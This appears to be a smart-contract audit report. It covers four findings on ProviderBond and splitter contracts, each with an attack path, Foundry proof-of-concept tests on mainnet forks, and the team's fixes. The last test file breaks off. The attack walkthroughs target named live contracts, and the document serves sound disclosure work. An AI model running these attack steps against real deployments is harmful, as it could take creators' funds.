# [L-01] ProviderBond's "exit before a second slash" promise fails for late or two-step exits, including the dashboard's own flow

## Severity

Low

## Location

`ProviderBond.sol#L16-L20`, `ProviderBond.sol#L132-L133`, `ProviderBond.sol#L152`, `ProviderBond.sol#L211`, `bond-steps.tsx#L191`, `bond-steps.tsx#L223`

## Summary

The NatSpec, the README and the `/bond` page promise that after one slash, a creator can always take the rest out before a second one. That only holds for a request made by `slash time + 30 days − cooldown`, which is day 16 at the proposed 14-day cooldown. A later request is still cooling when the next slash becomes possible.

The dashboard leads creators past that deadline. A creator who first withdraws part of the bond can only ask for the rest once that part is out.

## Description

```solidity
// :133  a request matures a full cooldown later, and replaces any earlier request
b.withdrawReadyAt = uint64(block.timestamp) + cooldown;
// :152  a slash proposed before maturity blocks the exit
if (id != 0 && slashes[id].proposedAt < b.withdrawReadyAt) revert SlashOpen();
// :211  the next slash is possible 30 days after the previous one ran
nextSlashAt[s.provider] = uint64(block.timestamp) + SLASH_INTERVAL;
```

- **The promise rests on one comparison.** The docs (NatSpec `:16-20`, `README.md:151-152`, `/bond`) compare the 30 days with **one** cooldown. That only works for a request made right after the slash.
- **A late request loses.** A request made after `nextSlashAt − cooldown` matures after `nextSlashAt`. A second slash proposed at `nextSlashAt` has `proposedAt < withdrawReadyAt`, so it blocks the exit and runs first.
- **The dashboard's two-step exit loses too.**
- The contract keeps a single request (`:132-133`).
- The dashboard shows "Take your bond out" only while nothing is pending (`bond-steps.tsx:191`), and "Withdraw" only once the pending part has matured (`:223`).
- So a part asked for on day 10 is withdrawn on day 24. The rest, asked for then, matures on day 38, after a second slash became possible on day 30.
- At a 14-day cooldown, any partial request made between day 2 and day 16 ends this way.
- **Nothing warns the creator.** Neither the docs nor the dashboard state the deadline.

## Attack path

1. The slasher slashes a creator once, by up to 20%.
2. The creator asks for the rest after the deadline. Or, following the dashboard, it asks for a part first and the rest later.
3. At `nextSlashAt`, the slasher proposes a second slash. The request hasn't matured yet, so the slash blocks the exit.
4. The second slash runs, and up to another 20% of the rest is gone.

## Impact

- **An honest creator loses a second capped slash** that the docs say can't happen: up to 20% of the rest at the proposed settings, and up to 50% at the cap.
- **The dashboard's normal flow is enough.** No owner action is needed.
- **The owner can make it worse.** Raising the cooldown or `maxSlashBps` mid-exit adds to the loss, because both are read live (`:133`, `:172`).

## Likelihood

Low. The trusted slasher has to slash the same creator twice, within its caps. But the creator needs to make no mistake.

## Proof of concept

`contracts/robinhood/test/poc/LateExitRequestCaughtBySecondSlash.t.sol` deploys ProviderBond with the README's proposed settings on a Robinhood Chain fork, using the real $AUTONOMO.

```bash
cd contracts/robinhood
forge test --match-path test/poc/LateExitRequestCaughtBySecondSlash.t.sol -vv
```

| Creator (500,000 AUT bonded, slashed 100,000) | Asks to withdraw | Second slash at `nextSlashAt` | Leaves with |
| --- | --- | --- | --- |
| early | The rest (400,000) on day 16, which is `nextSlashAt − cooldown` | Impossible: nothing left to slash | 400,000 AUT |
| late | The rest, one second later | 80,000. It blocks the exit, then runs | 320,000 AUT |
| twoStep | 150,000 on day 10, withdrawn on day 24; then the rest (250,000) | 50,000. It blocks the exit, then runs | 350,000 AUT |

Full test file:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ProviderBond} from "../../src/ProviderBond.sol";

contract LateExitRequestCaughtBySecondSlashTest is Test {
    IERC20 constant AUT = IERC20(0xE83C85E1eaD16FCFe85401E2b337Fb4FB5B5cC96);

    function test_lateOrTwoStepExitCostsASecondSlash() public {
        vm.createSelectFork(vm.envOr("ROBINHOOD_RPC_URL", string("https://rpc.mainnet.chain.robinhood.com")));

        //@test the bond as the README proposes it: 14-day cooldown, 3-day dispute window, 20% max slash, 50% refund
        address slasher = makeAddr("slasher");
        address payer = makeAddr("payer");
        ProviderBond bond = new ProviderBond(AUT, makeAddr("owner"), slasher, 100_000e18, 14 days, 3 days, 2_000, 5_000);

        //@test three creators bond 500,000 AUT each
        address early = makeAddr("asksAtTheDeadline");
        address late = makeAddr("asksOneSecondLater");
        address twoStep = makeAddr("asksEarlyInTwoSteps");
        address[3] memory creators = [early, late, twoStep];
        uint256[3] memory firstSlash;
        for (uint256 i; i < 3; i++) {
            deal(address(AUT), creators[i], 500_000e18);
            vm.startPrank(creators[i]);
            AUT.approve(address(bond), 500_000e18);
            bond.deposit(500_000e18);
            vm.stopPrank();
        }

        //@test the slasher slashes all three by the maximum 20% (100,000 AUT); the slashes run after the dispute window
        for (uint256 i; i < 3; i++) {
            vm.prank(slasher);
            firstSlash[i] = bond.proposeSlash(creators[i], 100_000e18, payer, "first");
        }
        vm.warp(block.timestamp + 3 days);
        for (uint256 i; i < 3; i++) bond.executeSlash(firstSlash[i]);
        uint256 next = bond.nextSlashAt(early); // slash time + 30 days
        uint256 slashedAt = next - 30 days;

        //@test twoStep acts early, on day 10: the dashboard way, first a partial (150,000) to trim its bond
        vm.warp(slashedAt + 10 days);
        vm.prank(twoStep);
        bond.requestWithdraw(150_000e18);

        //@test early asks for the rest at next - cooldown (day 16); late asks one second after
        vm.warp(next - 14 days);
        vm.prank(early);
        bond.requestWithdraw(400_000e18);
        vm.warp(next - 14 days + 1);
        vm.prank(late);
        bond.requestWithdraw(400_000e18);

        //@test day 24: twoStep's partial matures, it withdraws it, and only now can it ask for the rest (250,000)
        vm.warp(slashedAt + 24 days);
        vm.prank(twoStep);
        bond.withdraw();
        vm.prank(twoStep);
        bond.requestWithdraw(250_000e18);

        //@test at nextSlashAt the slasher tries again: early has nothing left to slash
        vm.warp(next);
        vm.expectRevert(ProviderBond.AmountTooHigh.selector);
        vm.prank(slasher);
        bond.proposeSlash(early, 1, payer, "second");
        vm.prank(early);
        bond.withdraw();

        //@test late and twoStep are still cooling, so their rest is fully slashable: a second 20% slash on each
        vm.startPrank(slasher);
        uint256 secondLate = bond.proposeSlash(late, 80_000e18, payer, "second");
        uint256 secondTwoStep = bond.proposeSlash(twoStep, 50_000e18, payer, "second");
        vm.stopPrank();

        //@test the open slash blocks late's exit; the second slashes run
        vm.warp(next + 1);
        vm.expectRevert(ProviderBond.SlashOpen.selector);
        vm.prank(late);
        bond.withdraw();
        vm.warp(next + 3 days);
        bond.executeSlash(secondLate);
        bond.executeSlash(secondTwoStep);
        vm.prank(late);
        bond.withdraw();
        vm.warp(slashedAt + 38 days);
        vm.prank(twoStep);
        bond.withdraw();

        //@test docs promise 400,000 to each: early gets it; late loses 80,000; twoStep, who acted on day 10, loses 50,000
        assertEq(AUT.balanceOf(early), 400_000e18);
        assertEq(AUT.balanceOf(late), 320_000e18);
        assertEq(AUT.balanceOf(twoStep), 350_000e18);
    }
}
```

Test run result:

```bash
$ forge test --match-path test/poc/LateExitRequestCaughtBySecondSlash.t.sol -vv
Ran 1 test for test/poc/LateExitRequestCaughtBySecondSlash.t.sol:LateExitRequestCaughtBySecondSlashTest
[PASS] test_lateOrTwoStepExitCostsASecondSlash() (gas: 3111139)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 8.92s (8.92s CPU time)
Ran 1 test suite in 8.93s (8.92s CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

## Recommendation

Cap a request made inside the 30 days at `nextSlashAt`:

```solidity
// requestWithdraw
uint64 readyAt = uint64(block.timestamp) + cooldown;
uint64 next = nextSlashAt[msg.sender];
if (block.timestamp < next && readyAt > next) readyAt = next;
b.withdrawReadyAt = readyAt;
```

In the dashboard, while a partial request is pending after a slash, offer "ask for everything". Otherwise, a creator who asks for a partial on day 16 or later still asks for the rest too late.

## Team Response

Fixed.

Confirmed, including the dashboard path.

One correction to reachability: ProviderBond is deployed. It has been live on Robinhood Chain at `0x27f0271e3Dd8F15Eb2AA34032C05343e3eDF72fA` since Nov 21, with the README's proposed settings (14-day cooldown, 3-day dispute window, 20% max slash, 50% refund). The README's "not deployed yet" line was stale; that's our mistake, and it is corrected in the v2 change. Read on Nov 27: `totalBonded` is 0 and `nextSlashId` is 1, so no bond and no slash has ever existed there, and nobody is exposed. The same applies to I-01 and I-02.

Because nothing is bonded, we fixed it in the contract rather than documenting a deadline. In v2, `requestWithdraw` caps `withdrawReadyAt` at `nextSlashAt` while the 30-day interval runs (`ProviderBond.sol:136-145` in v2). Outside that interval the cooldown is unchanged. The cap is enough:

- No slash can be proposed before `nextSlashAt`.
- At that moment the pending amount is already out of `slashable`.
- A slash opened in that same second has `proposedAt == withdrawReadyAt`, so the `proposedAt < withdrawReadyAt` test is false and it doesn't block.

This also covers the owner raising the cooldown or `maxSlashBps` mid-exit: a request made inside the interval matures by `nextSlashAt`, whatever the cooldown, and `setParams` never touches a request that is already pending.

We ran the PoC's steps on v2 with the same amounts (`test/poc/KannPocsFixed.t.sol`, on a stand-in token, no fork): early, late and twoStep each leave with 400,000. One behaviour we kept on purpose: asking again after a request has matured still restarts the cooldown and puts the matured amount back in reach (`test_extra_rerequest_after_maturity_restarts_cooldown`); the dashboard handles it. The 24 original tests are unchanged and pass, `test/AuditFixes.t.sol` adds 11, and the whole folder passes, 101 tests, including a fork test that runs a bond, a slash and an exit with the real token.

v2 is live, v1 is retired, and the dashboard changes have shipped:

- `ProviderBondV2` at `0xd76CbD6f38649aA13Ac1817c8451A655f2E90E51` on Robinhood Chain, block 125558338 (Nov 29), tx `0xa6c6becbbba09733f3a00330d1bf0b8fa32ba5a7642dd46e3473a9b52141c37d`. Settings: 100,000 token floor, 14-day cooldown, 3-day dispute window, 20% max slash, 50% refund. The owner is the Safe `0x17FcE7bf409AAF980bc5f1eCfb927BD53628Ed6D`, and the slasher is `0x91516057fc1768326604F969935A98A67ED10c19`, a hardware wallet. Built from the repo, the runtime code matches what is on chain, apart from the metadata stamp, and the source is verified on Blockscout.
- The contract is now named `ProviderBondV2` (`contracts/robinhood/src/ProviderBondV2.sol`), so v1's source stays in the repo beside it as `ProviderBond`. Only the name changed: with the metadata stamp off, it compiles to the same runtime code as the reviewed file (commit `d97f0f2470`).
- v1 is retired in two separate owner transactions: `setParams` with `minBond` at `type(uint128).max` (tx `0xc697f687f43ff9454f816b4ef3942ab2034ce5932db57973c112599fb5f180da`), then `setSlasher(0x000000000000000000000000000000000000dEaD)` (tx `0x0986999c2ea858c7bc53861c33faecf27e35cc7186c06a14c83d84efd363bc96`), so a mistaken deposit can't be slashed. v1 never held a bond, and no slash was ever opened on it.
- Dashboard (commit `23c5409304`): while a request for part of the bond is pending, it offers "Ask for everything instead". Once a request has matured, it shows Withdraw first, and the "ask again" option warns that asking again restarts the wait and puts the matured amount back in reach of a new slash. After a slash, it shows the date before which no second slash can be opened, and says a withdrawal asked for before then matures by that day at the latest. The cap is computed in the app by the same rule as `requestWithdraw` (`withdrawReadyIfAsked` in `src/lib/trust/bond-rules.ts`, with a test).

Not checked in production: no bond or slash exists on the real chain yet, so these were checked against a local fork.

Status: fixed in v2, deployed.

# [L-02] One issuer freeze of a shared address locks every creator's revenue

## Severity

Low

## Location

`BurnSplitterV2.sol#L86-L89`, `BaseSplitter.sol#L34-L37`

## Summary

Every splitter sends its 5% to the same immutable address: the BuybackBurner for USDG on Robinhood Chain, and the reserve Safe for USDC on Base. `flush` makes that transfer in the same transaction as the creator's 95%. If the issuer freezes the shared address, every creator's `flush` reverts. Their revenue stays in the splitters until the issuer lifts the restriction.

## Description

```solidity
// BurnSplitterV2.sol:86-89 (BaseSplitter.sol:34-37 is the same with USDC and the reserve)
if (toBurn > 0) token.safeTransfer(token == autonomo ? DEAD : buyback, toBurn); // 5%  -> shared address
toRecipient = balance - toBurn;
token.safeTransfer(recipient, toRecipient);                                       // 95% -> creator
```

- **The 5% transfer runs first** (`:86`). If it fails, the whole call reverts, and the creator's transfer (`:89`) never happens.
- **The address is shared and fixed.** The factory gives every splitter the same `buyback` (on Base, `reserve`) as an immutable.
- **Both issuers can block an address.** Paxos can freeze any USDG address, and Circle can blacklist any USDC address.
- **There is no other way out.** `flush` is the only exit from a splitter, and nothing can be changed after deployment.

## Attack path

1. Creators' splitters hold USDG revenue.
2. Paxos freezes the BuybackBurner.
3. Every `flush(USDG)` reverts with `TransferFailed()`, whether called directly or through the factory.
4. New payments keep arriving, and they are locked too.

On Base, the same happens when Circle blacklists the reserve Safe.

## Impact

- **Creators can't withdraw their revenue** while the restriction lasts: USDG on Robinhood Chain, USDC on Base. If it is never lifted, the revenue stays locked for good.
- **Creators pay for a restriction on Autonomo's address,** even though the locked money is theirs.
- **Nothing is stolen.** The live splitters hold only cents today, and exposure grows with payment volume.

## Likelihood

Very low. The issuer would have to act against Autonomo's own BuybackBurner or reserve Safe, and no attacker can force that.

## Proof of concept

`contracts/robinhood/test/poc/SharedAddressFreezeLocksCreatorRevenue.t.sol` runs one test on forks of both chains, using the live contracts and the issuers' real roles.

```bash
cd contracts/robinhood
forge test --match-path test/poc/SharedAddressFreezeLocksCreatorRevenue.t.sol -vv
```

|  | Robinhood Chain | Base |
| --- | --- | --- |
| Restricted address | BuybackBurner `0x4d0D…8464` | Reserve Safe `0x92a9…7354` |
| Issuer action | USDG `freeze`, sent by the real `ASSET_PROTECTION_ROLE` holder | USDC `blacklist`, sent by the real `blacklister()` |
| Splitters | The live v2 splitter and a new creator's v2 splitter, 100 USDG each (plus the live v1 splitter, as supporting evidence) | Two new creators' splitters, 1,000 USDC each |
| While restricted | Every `flush` reverts with `TransferFailed()`, including the factory path | Both flushes revert with `TransferFailed()` |
| After the restriction is lifted | Each splitter pays 95 / 5 | Each creator receives 950 USDC |

Full test file:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IUSDG is IToken {
    function freeze(address) external;
    function unfreeze(address) external;
}

interface IUSDC is IToken {
    function blacklister() external view returns (address);
    function blacklist(address) external;
    function unBlacklist(address) external;
}

interface IFactory {
    function splitterOf(address recipient) external view returns (address);
    function deploy(address recipient) external returns (address);
    function flush(address recipient, address[] calldata tokens) external returns (address);
}

interface ISplitter {
    function flush(address token) external returns (uint256, uint256);
}

contract SharedAddressFreezeLocksCreatorRevenueTest is Test {
    // Robinhood Chain (live)
    IUSDG constant USDG = IUSDG(0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168);
    IFactory constant FACTORY_V2 = IFactory(0x8691b73eBE4064FbAaeF05Ea893cD2e5584b2C37);
    IFactory constant FACTORY_V1 = IFactory(0x70a76f1E4bB8e8Ffa2A8451beB93c1900C45bbD8);
    address constant BUYBACK = 0x4d0D18a0EcbA457a4A8DB093553EaDEC37D08464; // shared by every splitter
    address constant PAXOS_FREEZER = 0x3Af3e85f4f97De7AD0f000B724Fb77fE5ffc024B; // USDG ASSET_PROTECTION_ROLE
    address constant USDG_SOURCE = 0x8366a39CC670B4001A1121B8F6A443A643e40951; // v4 PoolManager, holds USDG
    address constant SAFE = 0x92a99FBD386F87277b6009BFF4C56728Ec5f7354; // payee of the live splitters; Base reserve

    // Base (live)
    IUSDC constant USDC = IUSDC(0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913);
    IFactory constant BASE_FACTORY = IFactory(0xd15fe8Df1074De6B65fbDb888cEd73531c2100d6);

    bytes4 constant TRANSFER_FAILED = bytes4(keccak256("TransferFailed()")); // SafeTransfer, shared/Interfaces.sol

    function test_oneFreezeOfASharedAddressLocksEveryCreatorsRevenue() public {
        vm.createSelectFork(vm.envOr("ROBINHOOD_RPC_URL", string("https://rpc.mainnet.chain.robinhood.com")));

        //@test three splitters on Robinhood: the live v2 one, the live v1 one (out of scope, supporting) and a new creator's v2 one
        address alice = makeAddr("alice");
        address[3] memory splitters = [FACTORY_V2.splitterOf(SAFE), FACTORY_V1.splitterOf(SAFE), FACTORY_V2.deploy(alice)];
        address[3] memory payees = [SAFE, SAFE, alice];

        //@test each one receives a 100 USDG payment
        vm.startPrank(USDG_SOURCE);
        for (uint256 i; i < 3; i++) USDG.transfer(splitters[i], 100e6);
        vm.stopPrank();

        //@test Paxos freezes one address: Autonomo's BuybackBurner
        vm.prank(PAXOS_FREEZER);
        USDG.freeze(BUYBACK);

        //@test every creator's flush fails on the 5% leg: nobody is paid, the USDG stays in the splitter
        for (uint256 i; i < 3; i++) {
            uint256 held = USDG.balanceOf(splitters[i]);
            uint256 paid = USDG.balanceOf(payees[i]);
            vm.expectRevert(TRANSFER_FAILED);
            ISplitter(splitters[i]).flush(address(USDG));
            assertEq(USDG.balanceOf(splitters[i]), held);
            assertEq(USDG.balanceOf(payees[i]), paid);
        }

        //@test the factory path fails the same way, so there is no other way out
        address[] memory usdgOnly = new address[](1);
        usdgOnly[0] = address(USDG);
        vm.expectRevert(TRANSFER_FAILED);
        FACTORY_V2.flush(alice, usdgOnly);

        //@test the creator is not frozen: USDG sent to alice directly still arrives
        vm.prank(USDG_SOURCE);
        USDG.transfer(alice, 1);
        assertEq(USDG.balanceOf(alice), 1);

        //@test control: unfreeze and the same flushes pay 95 / 5, so the freeze alone held every creator's money
        vm.prank(PAXOS_FREEZER);
        USDG.unfreeze(BUYBACK);
        for (uint256 i; i < 3; i++) {
            uint256 held = USDG.balanceOf(splitters[i]);
            uint256 paid = USDG.balanceOf(payees[i]);
            uint256 burned = USDG.balanceOf(BUYBACK);
            ISplitter(splitters[i]).flush(address(USDG));
            assertEq(USDG.balanceOf(payees[i]) - paid, held - held * 500 / 10_000);
            assertEq(USDG.balanceOf(BUYBACK) - burned, held * 500 / 10_000);
        }

        // ---------------------------------------------------------------- Base: same design, USDC, shared reserve
        vm.createSelectFork(vm.envOr("BASE_RPC_URL", string("https://mainnet.base.org")));

        //@test two creators' Base splitters each receive a 1,000 USDC payment
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        address sBob = BASE_FACTORY.deploy(bob);
        address sCarol = BASE_FACTORY.deploy(carol);
        deal(address(USDC), sBob, 1_000e6);
        deal(address(USDC), sCarol, 1_000e6);

        //@test Circle blacklists one address: Autonomo's reserve Safe
        vm.prank(USDC.blacklister());
        USDC.blacklist(SAFE);

        //@test both creators' flushes fail on the 5% leg, and their USDC stays locked
        vm.expectRevert(TRANSFER_FAILED);
        ISplitter(sBob).flush(address(USDC));
        vm.expectRevert(TRANSFER_FAILED);
        ISplitter(sCarol).flush(address(USDC));
        assertEq(USDC.balanceOf(sBob), 1_000e6);
        assertEq(USDC.balanceOf(sCarol), 1_000e6);
        assertEq(USDC.balanceOf(bob) + USDC.balanceOf(carol), 0);

        //@test control: unblacklist and each creator is paid 950, the reserve 50
        vm.prank(USDC.blacklister());
        USDC.unBlacklist(SAFE);
        uint256 reserveBefore = USDC.balanceOf(SAFE);
        ISplitter(sBob).flush(address(USDC));
        ISplitter(sCarol).flush(address(USDC));
        assertEq(USDC.balanceOf(bob), 950e6);
        assertEq(USDC.balanceOf(carol), 950e6);
        assertEq(USDC.balanceOf(SAFE) - reserveBefore, 100e6);
    }
}
```

Test run result:

```bash
$ forge test --match-path test/poc/SharedAddressFreezeLocksCreatorRevenue.t.sol -vv
Ran 1 test for test/poc/SharedAddressFreezeLocksCreatorRevenue.t.sol:SharedAddressFreezeLocksCreatorRevenueTest
[PASS] test_oneFreezeOfASharedAddressLocksEveryCreatorsRevenue() (gas: 2342187)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 22.56s (22.55s CPU time)
Ran 1 test suite in 22.56s (22.56s CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

## Recommendation

In the next splitter version, park the 5% at the factory when its transfer fails, so the creator is still paid, and let anyone forward it later:

```solidity
// Splitter (factory = msg.sender in the constructor)
if (toBurn > 0 && !token.tryTransfer(token == autonomo ? DEAD : buyback, toBurn)) {
    token.safeTransfer(factory, toBurn);
    emit BurnParked(token, toBurn);
}
token.safeTransfer(recipient, balance - toBurn);

// Factory: anyone can forward parked shares, only to the fixed burner
function forwardBurn(address token) external {
    if (token != autonomo && token != usdg) revert NotBurnToken();
    uint256 amount = IERC20(token).balanceOf(address(this));
    if (amount > 0) token.safeTransfer(token == autonomo ? DEAD : buyback, amount);
}
```

`tryTransfer` runs `SafeTransfer`'s checks but returns `false` instead of reverting. `BaseSplitter` takes the same change, with the reserve. For the deployed splitters, which can't change, monitor `USDG.isFrozen(BuybackBurner)` and `USDC.isBlacklisted(reserve)`.

## Team Response

Acknowledged.

Confirmed. The 5% transfer runs first and every splitter shares the same address, so a freeze of the BuybackBurner or a blacklist of the reserve Safe would hold every creator's `flush`. We agree with Low: it needs the issuer to act against our own address.

The deployed splitters can't change, so for those we acknowledge the risk and monitor `USDG.isFrozen(BuybackBurner)` and `USDC.isBlacklisted(reserve)` daily. The check alerts the team chat, so a freeze would be known within a day and raised with the issuer. We'll take the recommended change in the next splitter version on both chains: when the 5% transfer fails, it's parked at the factory, and anyone can forward it later with `forwardBurn`. The new factory will be added to the daily freeze check when it's deployed.

Status: acknowledged, fix in the next version.

# [I-01] An expired slash keeps holding the withdrawal it blocked; the README lists expiry as a release written into the contract

## Severity

Informational

## Location

`ProviderBond.sol#L152`, `ProviderBond.sol#L192-L193`, `ProviderBond.sol#L203`, `README.md#L154-L155`

## Summary

Among the "Limits written into the contract", the README says a slash holds a withdrawal *"until that slash runs, is cancelled or expires"* (`README.md:154-155`). But `withdraw` never checks expiry, so an expired slash holds the withdrawal until someone calls `cancelSlash`.

## Description

```solidity
// :152  withdraw: any open slash proposed before maturity blocks, expired or not
if (id != 0 && slashes[id].proposedAt < b.withdrawReadyAt) revert SlashOpen();
// :203  executeSlash: past executableAt + 7 days the slash can no longer run
if (block.timestamp < s.executableAt || block.timestamp > uint256(s.executableAt) + EXECUTION_GRACE) revert NotReady();
```

Anyone may cancel an expired slash (`:192-193`), but the app never sends `cancelSlash`.

## Attack path

1. A creator asks to withdraw. The slasher opens a slash during the cooldown and never runs it.
2. The slash expires, but `withdraw` keeps reverting with `SlashOpen` until someone cancels the slash.

## Impact

The withdrawal is held past the bound the docs give. No funds are lost: one `cancelSlash` from anyone releases it.

## Likelihood

Low. It needs a slash that was left to lapse.

## Proof of concept

`contracts/robinhood/test/poc/ExpiredSlashStillHoldsWithdrawal.t.sol` runs ProviderBond with the README's proposed settings on a Robinhood Chain fork, using the real $AUTONOMO.

```bash
cd contracts/robinhood
forge test --match-path test/poc/ExpiredSlashStillHoldsWithdrawal.t.sol -vv
```

| Moment | Result |
| --- | --- |
| Maturity (the slash has expired) | `executeSlash` reverts with `NotReady`, and `withdraw` reverts with `SlashOpen` |
| A year later | `withdraw` still reverts with `SlashOpen` |
| After a stranger's `cancelSlash` | The creator receives all 200,000 AUT |

Full test file:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ProviderBond} from "../../src/ProviderBond.sol";

contract ExpiredSlashStillHoldsWithdrawalTest is Test {
    IERC20 constant AUT = IERC20(0xE83C85E1eaD16FCFe85401E2b337Fb4FB5B5cC96);

    function test_expiredSlashHoldsTheWithdrawalUntilSomeoneCancels() public {
        vm.createSelectFork(vm.envOr("ROBINHOOD_RPC_URL", string("https://rpc.mainnet.chain.robinhood.com")));

        //@test the bond as the README proposes it: 14-day cooldown, 3-day dispute window, 20% max slash
        address slasher = makeAddr("slasher");
        ProviderBond bond = new ProviderBond(AUT, makeAddr("owner"), slasher, 100_000e18, 14 days, 3 days, 2_000, 5_000);
        address creator = makeAddr("creator");
        deal(address(AUT), creator, 200_000e18);
        vm.startPrank(creator);
        AUT.approve(address(bond), 200_000e18);
        bond.deposit(200_000e18);

        //@test the creator asks to take the whole bond out
        bond.requestWithdraw(200_000e18);
        vm.stopPrank();
        (,, uint64 readyAt) = bond.bonds(creator);

        //@test an hour later the slasher opens a slash during the cooldown, and nobody ever runs it
        vm.warp(block.timestamp + 1 hours);
        vm.prank(slasher);
        uint256 id = bond.proposeSlash(creator, 40_000e18, address(0), "lapsed");
        (,,,,, uint64 executableAt,) = bond.slashes(id);

        //@test at maturity the slash has expired (executableAt + 7 days has passed): it can never run
        vm.warp(readyAt);
        assertGt(block.timestamp, uint256(executableAt) + 7 days);
        vm.expectRevert(ProviderBond.NotReady.selector);
        bond.executeSlash(id);

        //@test the docs say expiry frees the withdrawal, but withdraw still reverts
        vm.expectRevert(ProviderBond.SlashOpen.selector);
        vm.prank(creator);
        bond.withdraw();

        //@test a year later it is still held, and the expired slash still blocks new proposals too
        vm.warp(readyAt + 365 days);
        vm.expectRevert(ProviderBond.SlashOpen.selector);
        vm.prank(creator);
        bond.withdraw();
        vm.expectRevert(ProviderBond.SlashOpen.selector);
        vm.prank(slasher);
        bond.proposeSlash(creator, 1, address(0), "new");

        //@test only an extra transaction ends it: any stranger cancels, and the creator leaves with everything
        vm.prank(makeAddr("stranger"));
        bond.cancelSlash(id);
        vm.prank(creator);
        bond.withdraw();
        assertEq(AUT.balanceOf(creator), 200_000e18);
    }
}
```

Test run result:

```bash
$ forge test --match-path test/poc/ExpiredSlashStillHoldsWithdrawal.t.sol -vv
Ran 1 test for test/poc/ExpiredSlashStillHoldsWithdrawal.t.sol:ExpiredSlashStillHoldsWithdrawalTest
[PASS] test_expiredSlashHoldsTheWithdrawalUntilSomeoneCancels() (gas: 2310428)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 4.36s (4.36s CPU time)
Ran 1 test suite in 4.37s (4.36s CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

## Recommendation

In `withdraw`, ignore an open slash once it has expired:

```solidity
if (
    id != 0 && slashes[id].proposedAt < b.withdrawReadyAt
        && block.timestamp <= uint256(slashes[id].executableAt) + EXECUTION_GRACE
) revert SlashOpen();
```

## Team Response

Fixed.

Confirmed. The contract is deployed with nothing bonded (see L-01). `withdraw` doesn't check expiry, so "or expires" in the README and the dashboard isn't what v1 does.

Fixed in v2, in the same change as L-01:

- New view `activeSlashOf(provider)` (`ProviderBond.sol:247` in v2) returns the open slash only while it can still run. It ignores a slash that expired unexecuted.
- `withdraw` reads `activeSlashOf` in place of `openSlashOf` (`:163`), so an expired slash holds nothing, even before anyone clears it.
- `proposeSlash` also reads it, and clears an expired slash left in storage (`:185`), so a stale id can't linger or block a new slash.
- `cancelSlash` is unchanged for callers: owner or slasher any time, anyone once the slash is no longer live.

We ran the PoC's steps on v2: the creator withdraws all 200,000 at maturity with no cancel, and the slasher can open a new slash afterwards (`test_F4_expired_slash_does_not_hold_withdrawal`, `test_F4_expired_slash_is_replaced_by_new_one`, and the reported scenario in `test/poc/KannPocsFixed.t.sol`). With that, "runs, is cancelled or expires" in the README is true of the contract.

v2 is live at `0xd76CbD6f38649aA13Ac1817c8451A655f2E90E51`; the details are under L-01. The app reads `activeSlashOf` since Nov 29 (`readBondState` in `src/lib/trust/bond.ts`), and `openSlashOf` is gone from the site's ABI, so the dashboard's held state and the contract's `withdraw` agree. The public slash list reads `SlashesVoided` too, and shows an expired or voided slash as such, with a line saying it holds no withdrawal back. On a local fork against the deployed contract, a slash was opened and left to expire (`activeSlashOf` 0 while `openSlashOf` still held the id), and the withdrawal went through without a cancel (commit `1bdbf632f4`).

Status: fixed and deployed.

# [I-02] Replacing the slasher leaves every slash it opened live, so a stolen slasher key still collects the refund share of every bond

## Severity

Informational

## Location

`ProviderBond.sol#L244-L248`, `ProviderBond.sol#L193`, `ProviderBond.sol#L200-L203`, `README.md#L161-L163`

## Summary

The docs present the owner's power to replace the slasher as the check on it (`README.md:161-163`). But `setSlasher` only swaps the address. The slashes the old key opened stay live. Anyone can run them after the dispute window, paying the refund share to the payer the old key named.

## Description

```solidity
// :244-248  setSlasher swaps the address and touches no open slash
function setSlasher(address slasher_) external onlyOwner {
    if (slasher_ == address(0)) revert ZeroAddress();
    slasher = slasher_;
    emit SlasherSet(slasher_);
}
// :200-203  executeSlash: anyone, once the window ends; nothing asks who proposed it
function executeSlash(uint256 id) external nonReentrant {
    Slash memory s = slashes[id];
    if (s.provider == address(0) || openSlashOf[s.provider] != id) revert NoSlash();
    if (block.timestamp < s.executableAt || block.timestamp > uint256(s.executableAt) + EXECUTION_GRACE) revert NotReady();
```

- **One key can hit every creator.** It can open the largest slash on every creator at once, naming itself as the payer.
- **Only a cancel stops them:** `cancelSlash`, before `executableAt` (`:193`). A Safe batch of "replace + cancel" can be reverted by the old key re-proposing a slash under a new id. So the owner must replace the slasher first, then cancel.

## Attack path

1. With the slasher key, open the largest slash on every creator, with the attacker as payer.
2. The owner replaces the slasher.
3. After the dispute window, run every slash.

## Impact

If the owner only replaces the slasher, the attacker receives `maxSlashBps × refundBps` of every bond: 10% at the proposed settings. The same amount is burned. Each creator still loses at most one capped slash, and nothing is lost if the owner cancels in time.

## Likelihood

Low. It needs the slasher key, and no cancel within the dispute window.

## Proof of concept

`contracts/robinhood/test/poc/ReplacedSlasherSlashesStillRun.t.sol` runs ProviderBond with the README's proposed settings on a Robinhood Chain fork, using the real $AUTONOMO. Five creators bond 500,000 AUT each.

```bash
cd contracts/robinhood
forge test --match-path test/poc/ReplacedSlasherSlashesStillRun.t.sol -vv
```

| Owner's response | Thief receives |
| --- | --- |
| Replaces the slasher only | **250,000 AUT** (10% of all bonds) |
| One batch "replace + cancel all" | The batch reverts with `NoSlash` |
| Replaces the slasher, then cancels | 0 |

Full test file:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ProviderBond} from "../../src/ProviderBond.sol";

